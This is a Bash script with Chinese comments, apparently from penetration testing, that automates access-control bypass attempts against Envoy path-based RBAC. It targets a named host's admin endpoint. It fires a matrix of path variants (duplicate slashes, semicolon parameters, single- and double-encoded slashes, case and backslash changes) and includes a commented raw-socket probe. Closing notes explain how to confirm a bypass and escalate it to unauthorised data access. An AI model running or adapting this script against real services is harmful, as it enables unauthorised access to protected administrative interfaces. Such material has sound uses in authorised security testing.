#!/usr/bin/env bash
# Envoy RBAC 字面路径匹配绕过 —— 变体矩阵复核脚本
# 用法: bash envoy_rbac_path_variants.sh [BASE_URL] [SENSITIVE_PATH] [BEARER_TOKEN]
#   BASE_URL        例 https://apiv2.chat-fly.com
#   SENSITIVE_PATH  例 /v1/admin/agent/third_proxy（基线应被 Envoy 403）
#   BEARER_TOKEN    可选；有则区分「绕过成功」与「应用层业务拒绝」
# 判据：Envoy 拦截 = 403 + 小体积纯文本 + 无 x-envoy-upstream-service-time
#       绕过成功 = 401/200 + 应用 JSON + 出现 x-envoy-upstream-service-time
set -u
BASE="${1:?BASE_URL}"
P="${2:?SENSITIVE_PATH}"
TOK="${3:-}"

# 关键：--path-as-is 保留原始路径；--noproxy '*' 绕过本机系统代理；--http1.1 避免 H2 重整 :path
C=(curl -sS -k --noproxy '*' --path-as-is --http1.1 -D- -o /dev/stdout -m 15 -X POST)

probe () {  # $1=路径形态  $2=备注
  local path="$1" note="$2" hdr body code
  hdr=$(mktemp); body=$(mktemp)
  code=$( "${C[@]}" -o "$body" -D "$hdr" \
            -w '%{http_code} %{size_download}' \
            ${TOK:+-H "Authorization: Bearer $TOK"} \
            -H 'Content-Type: application/json' --data '{}' \
            "${BASE}${path}" )
  local up; up=$(grep -i '^x-envoy-upstream-service-time' "$hdr" | tr -d '\r' || true)
  printf '%-52s -> %-8s | %-38s | %s\n' "$path" "$code" "${up:-<no upstream hdr>}" "$note"
  head -c 160 "$body" | tr '\n' ' '; echo; echo
  rm -f "$hdr" "$body"
}

echo "===== ① 基线：字面路径（期望 Envoy 403，无 upstream 头） ====="
probe "$P" "baseline / expectation 403"

echo "===== ② 重复斜杠形态 ====="
probe "//${P#/}"                "双前导斜杠"
probe "///${P#/}"               "三前导斜杠"
d="${P%/*}"; f="${P##*/}"
probe "${d}//${f}"              "路径中段插入 //"
probe "${d}///${f}"             "中段三斜杠"

echo "===== ③ 矩阵参数 / 尾点形态（Envoy 不剥离 ; 段） ====="
probe "${P};x=1"                "分号矩阵参数 ;x=1"
probe "${P};.css"               "分号 + 伪静态后缀"
probe "${d}/${f%?}%2e"          "末字符 %2e（= .）"

echo "===== ④ 编码斜杠形态（单次 / 双重） ====="
probe "${P}%2f"                 "尾部 %2F"
probe "${P}%2F"                 "尾部 %2F 大写"
probe "${P}%252f"               "双重编码 %252f"
probe "${P}%252F"               "双重编码 %252F 大写"

echo "===== ⑤ 大小写变体 ====="
probe "${d}/$(echo "${f:0:1}" | tr 'a-z' 'A-Z')${f:1}"  "首字母大写"

echo "===== ⑥ 反斜杠变体（部分 Envoy/CDN 不把 \\ 当分隔符） ====="
probe "${P//\//\\}"             "全部 / 换 \\（摘要所列同族变体，需按目标实测）"

echo "===== ⑦ 规则形状确认：前缀 vs 精确 ====="
probe "${P}/extra"              "尾部追加段：仍 403 => 规则为前缀匹配"
probe "${P}a"                   "尾部粘连字符：不拦 => 非整段边界匹配"

# ---- 裸 socket 复核（排除客户端本地归一化）----
# python3 - <<'PY'
# import socket, ssl, sys
# host="apiv2.chat-fly.com"; path="//v1/admin/agent/third_proxy"
# s=ssl.create_default_context().wrap_socket(socket.create_connection((host,443),10),server_hostname=host)
# s.sendall((f"POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Type: application/json\r\n"
#            "Content-Length: 2\r\nConnection: close\r\n\r\n{}").encode())
# d=b""
# while True:
#     b=s.recv(4096)
#     if not b: break
#     d+=b
# print(d.decode(errors="replace"))
# PY

# ---- 结果解读 ----
# ① 若基线不是 403/小体积纯文本，说明该端点没被边缘 RBAC 拦，本手法不适用（换端点）。
# ② 基线与变体都 403 且体积一致 -> 客户端归一化了（缺 --path-as-is）或该网关做了归一化匹配。
# ③ 变体返回应用 JSON + upstream 头 -> 绕过成立；再看 body：
#      code 401 / "authentication required"  = 已到应用鉴权层（零凭据可证）
#      code 10001 / "IP 不在白名单"          = 应用层第二道门拦下，只算防御纵深失效
#      业务数据 / 后台对象                     = 才可升级为数据面越权